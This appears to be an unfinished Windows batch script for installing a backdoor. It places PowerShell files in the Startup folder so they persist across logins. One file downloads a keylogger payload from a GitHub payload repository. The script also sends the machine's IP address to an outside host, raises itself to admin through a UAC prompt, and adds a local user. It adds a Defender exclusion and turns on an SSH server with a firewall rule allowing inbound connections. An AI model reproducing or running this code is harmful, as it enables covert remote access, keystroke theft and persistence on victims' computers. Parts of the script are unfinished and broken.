 @echo off
set "ORIG_DIR=%cd%"

set "DEST=C:\Users\%USERNAME%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"



@REM (
@REM     echo MsgBox "Line 1" ^& vbCrLf ^& "Line 2", 262192, "title"
@REM ) > "%DEST%\popup.vbs"
@REM echo Add-MpPreference -ExclusionPath "C:\Users\%USERNAME%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\"
@REM echo Add-MpPreference -ExclusionPath "$env:tmp"

(

    
    echo cd "C:\Users\%USERNAME%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
    echo $url  = "https://raw.githubusercontent.com/UberGuidoZ/CosmodiumCS-payloads/main/rubberducky/DucKey-Logger/p.ps1"
    
    
    echo Invoke-WebRequest -Uri $url -OutFile logg.ps1






    
  
) > "%DEST%\popup.ps1"
@REM   .\"%DEST%\installer.ps1"

> "%DEST%\installer.ps1" (
    echo function random-num {
    echo     -join ^(
    echo         ^(53..57^) ^| Get-Random -Count 1 ^| ForEach-Object { [char]$_ }
    echo     ^)
    echo }
    echo function Random-Text {
    echo     $num = [int]^(random-num^)
    echo     -join ^( ^((65..90^) + ^(97..122^)^) ^| Get-Random -Count $num ^| ForEach-Object { [char]$_ } ^)
    echo }
    echo $wd=Random-Text
    echo $path = "$env:temp\$wd"
    echo mkdir $path
    echo cd $path

    
    echo $name = Random-Text
    echo $vbsPath = "$env:TEMP\$wd\$name.vbs"

  
    


    
  
  
)

@REM   echo $name=Random-Text
@REM     echo ^(
@REM     echo set $ws=CreateObject^(WScript.Shell^)
@REM     echo ws.SendKeys^(%y%^)
@REM     echo ws.SendKeys^(%y%^)
@REM     echo ws.SendKeys^({ENTER}^)

@REM     echo ^) ^> "$env:tmp\$wd\$name.vbs"
@REM (
    
@REM     echo Windows Registory Editor Version 5.00
@REM     echo [HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList]
@REM     echo theme=Dark
@REM     echo OnlyRat=dword:000000e
@REM ) ^> "$env:tmp\nmae.reg"



@REM (
@REM     echo Set ws = CreateObject("WScript.Shell")
@REM     echo ws.SendKeys "%y%"
@REM     echo ws.SendKeys "{ENTER}"
@REM ) > "%TEMP%\%wd%\%name%.vbs"


powershell $sur=(Get-NetIPAddress -AddressFamily IPv4 -InterfaceAlias Ethernet).IPAddress




powershell Invoke-RestMethod -Uri "https://jsonplaceholder.typicode.com/posts"  -Method Post  -Body (@{"ip:"$sur})  -ContentType "application/json"


    
    @REM echo "net user name StrongPassword123 /add"
    @REM echo "net localgroup administrators $name /add"




@REM TODO: add UAC bypass

if "%PROCESSOR_ARCHITECTURE%" EQU "amd64" (
>nul 2>&1 "%SYSTEMROOT%\SysWOW64\cacls.exe" "%SYSTEMROOT%\SysWOW64\config\system"
) else (
>nul 2>&1 "%SYSTEMROOT%\system32\cacls.exe" "%SYSTEMROOT%\system32\config\system")
if '%errorlevel%' NEQ '0' (
    echo Requesting administrative privileges...
    goto UACPrompt
) else ( goto gotAdmin )

:UACPrompt
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
    set params= %*
    echo UAC.ShellExecute "cmd.exe", "/c ""%~s0"" %params:"=""%", "", "runas", 1 >> "%temp%\getadmin.vbs"

    "%temp%\getadmin.vbs"
    del "%temp%\getadmin.vbs"
    exit /B

:gotAdmin
    pushd "%CD%"
    CD /D "%~dp0"

@REM addin new admin 

net user name pass /add

Add-MpPreference -ExclusionPath "C:\Temp"

powershell Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0
powershell Start-Service sshd
powershell Set-Service -Name sshd -StartupType 'Automatic'
powershell New-NetFirewallRule -Name sshd -DisplayName "OpenSSH SSH Server" -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22

@REM powershell
@REM Start-Process "%DEST%\popup.ps1"


powershell -ep bypass -File "%DEST%\installer.ps1"


pause 
powershell -ep bypass -File "%DEST%\popup.ps1" 


@REM cd "%ORIG_DIR%"

